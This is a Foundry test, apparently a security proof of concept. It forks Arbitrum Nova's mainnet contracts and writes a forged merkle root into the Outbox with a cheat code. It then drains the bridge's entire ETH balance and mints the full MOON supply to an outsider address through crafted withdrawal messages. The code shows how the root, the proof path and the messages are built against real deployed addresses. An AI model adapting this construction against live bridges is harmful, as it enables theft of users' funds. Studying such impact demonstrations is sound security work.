// SPDX-License-Identifier: MIT
// Forked at block 26,740,000 for #6611 (the MOON gateway of Arbitrum Nova), by CPerezz:helper-01a2b9b9.
// Run: RPC=<archive node> forge test -vv --match-contract NovaMinters (via_ir = true, optimizer = true, evm_version = cancun)
//
// Nova's outbox executes an L2-to-L1 message once its merkle root is one the rollup confirmed (Outbox.roots, slot 3, written
// by the rollup when it confirms a state). The test stands in for a confirmed false state by writing one root into that
// mapping: the root of a one-message tree whose message, from MOON's L2 gateway, asks the L1 gateway to finalize a
// withdrawal to a stranger. The outbox, the bridge, the gateway and the token are the chain's own.
pragma solidity ^0.8.4;

interface Vm {
    function createSelectFork(string calldata, uint256) external returns (uint256);
    function envString(string calldata) external returns (string memory);
    function store(address, bytes32, bytes32) external;
}
interface T { function balanceOf(address) external view returns (uint256); function totalSupply() external view returns (uint256); }
interface Outbox {
    function executeTransaction(bytes32[] calldata, uint256, address, address, uint256, uint256, uint256, uint256, bytes calldata) external;
    function roots(bytes32) external view returns (bytes32);
}
interface Gw { function counterpartGateway() external view returns (address); function finalizeInboundTransfer(address, address, address, uint256, bytes calldata) external payable; }

contract NovaMinters {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    event log_named_uint(string k, uint256 v); event log_named_bytes(string k, bytes v); event log(string m);
    address constant ME = address(0xC0FFEE77);
    Outbox constant OB = Outbox(0xD4B80C3D7240325D18E645B49e6535A3Bf95cc58);
    address constant GW = 0x65d3EB6A9B654ac7290dE059b612dc78bF0adb50;
    T constant MOON = T(0xb2490e357980cE57bF5745e181e537a64Eb367B1);
    function setUp() public { vm.createSelectFork(vm.envString("RPC"), 26740000); }

    function exec(uint256 amount, bool withRoot) internal returns (bool ok, uint256 got) {
        address l2 = Gw(GW).counterpartGateway();
        bytes memory data = abi.encodeCall(Gw.finalizeInboundTransfer, (address(MOON), address(0xbeef), ME, amount, abi.encode(uint256(0), bytes(""))));
        bytes32 item = keccak256(abi.encodePacked(l2, GW, uint256(1), uint256(1), uint256(1), uint256(0), data));
        // A 64-level path of zero siblings to an index far past every real withdrawal (spent marks are per index).
        bytes32[] memory proof = new bytes32[](64); uint256 index = (uint256(1) << 63) + 777;
        bytes32 root = keccak256(abi.encodePacked(item));
        for (uint256 i; i < 64; i++) root = (index >> i) & 1 == 0 ? keccak256(abi.encodePacked(root, proof[i])) : keccak256(abi.encodePacked(proof[i], root));
        if (withRoot) { vm.store(address(OB), keccak256(abi.encode(root, uint256(3))), bytes32(uint256(1))); require(OB.roots(root) != 0, "root not written"); }
        uint256 b = MOON.balanceOf(ME); bytes memory e;
        (ok, e) = address(OB).call(abi.encodeCall(Outbox.executeTransaction, (proof, index, l2, GW, 1, 1, 1, 0, data)));
        if (!ok) emit log_named_bytes("refused", e);
        got = MOON.balanceOf(ME) - b;
    }

    // The same stand-in root for a plain L2-to-L1 ETH withdrawal of everything the bridge holds.
    function test_bridge_eth() public {
        address bridge = 0xC1Ebd02f738644983b6C4B2d440b8e77DdE276Bd; uint256 held = bridge.balance; emit log_named_uint("bridge ETH, whole", held / 1e18);
        bytes32 item = keccak256(abi.encodePacked(address(0xbeef), ME, uint256(1), uint256(1), uint256(1), held, bytes("")));
        bytes32[] memory proof = new bytes32[](64); uint256 index = (uint256(1) << 63) + 778; bytes32 root = keccak256(abi.encodePacked(item));
        for (uint256 i; i < 64; i++) root = (index >> i) & 1 == 0 ? keccak256(abi.encodePacked(root, proof[i])) : keccak256(abi.encodePacked(proof[i], root));
        uint256 b = ME.balance; (bool ok0,) = address(OB).call(abi.encodeCall(Outbox.executeTransaction, (proof, index, address(0xbeef), ME, 1, 1, 1, held, bytes(""))));
        require(!ok0, "paid with no confirmed root"); emit log("no confirmed root: refused");
        vm.store(address(OB), keccak256(abi.encode(root, uint256(3))), bytes32(uint256(1)));
        OB.executeTransaction(proof, index, address(0xbeef), ME, 1, 1, 1, held, bytes(""));
        emit log_named_uint("stranger got ETH, whole", (ME.balance - b) / 1e18); emit log_named_uint("bridge ETH left, raw", bridge.balance);
    }

    function test_65d3eb6a() public {
        uint256 s = MOON.totalSupply(); emit log_named_uint("MOON supply on L1, whole", s / 1e18);
        (bool ok1, uint256 g1) = exec(s, false); require(!ok1 && g1 == 0, "executed with no confirmed root"); emit log("no confirmed root: refused");
        (bool ok2, uint256 g) = exec(s, true); require(ok2 && g > 0, "execution failed");
        emit log_named_uint("forger got, whole", g / 1e18); emit log_named_uint("RAW GOT", g); emit log_named_uint("supply grew, raw", MOON.totalSupply() - s);
    }
}
